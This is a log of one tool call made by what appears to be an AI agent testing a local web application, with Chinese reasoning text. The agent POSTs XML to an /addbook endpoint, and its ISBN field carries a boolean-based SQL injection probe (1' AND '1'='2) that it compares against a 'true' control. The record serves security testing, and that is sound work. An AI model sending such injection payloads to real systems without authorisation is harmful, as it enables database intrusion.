# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提交布尔假对照探针比对响应差异

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s，与布尔真对照组响应一致则说明无 SQL 解释路径","directly_call_identifier":"sqli_boolean_false_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"xml=%3C%3Fxml%20version%3D%221.0%22%3F%3E%0A%3CBook%3E%0A%20%20%3CTitle%3ESQLiBoolFalse%3C%2FTitle%3E%0A%20%20%3CISBN%3E1%27%20AND%20%271%27%3D%272%3C%2FISBN%3E%0A%20%20%3CEditor%3EJohn%20Doe%3C%2FEditor%3E%0A%20%20%3CPublisher%3ENY%20Publishing%20House%3C%2FPublisher%3E%0A%20%20%3CChapters%3E%0A%20%20%20%20%3CChapter%20id%3D%221%22%3E%0A%20%20%20%20%20%20%3CTitle%3EIntroduction%3C%2FTitle%3E%0A%20%20%20%20%20%20%3CAuthor%3EHans%20Solo%3C%2FAuthor%3E%0A%20%20%20%20%20%20%3CPages%3E1-42%3C%2FPages%3E%0A%20%20%20%20%20%20%3CContact%3Ehans%40nyph.com%3C%2FContact%3E%0A%20%20%20%20%3C%2FChapter%3E%0A%20%20%3C%2FChapters%3E%0A%3C%2FBook%3E","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5000/addbook"},"human_readable_thought":"提交布尔假对照探针比对响应差异"}
```

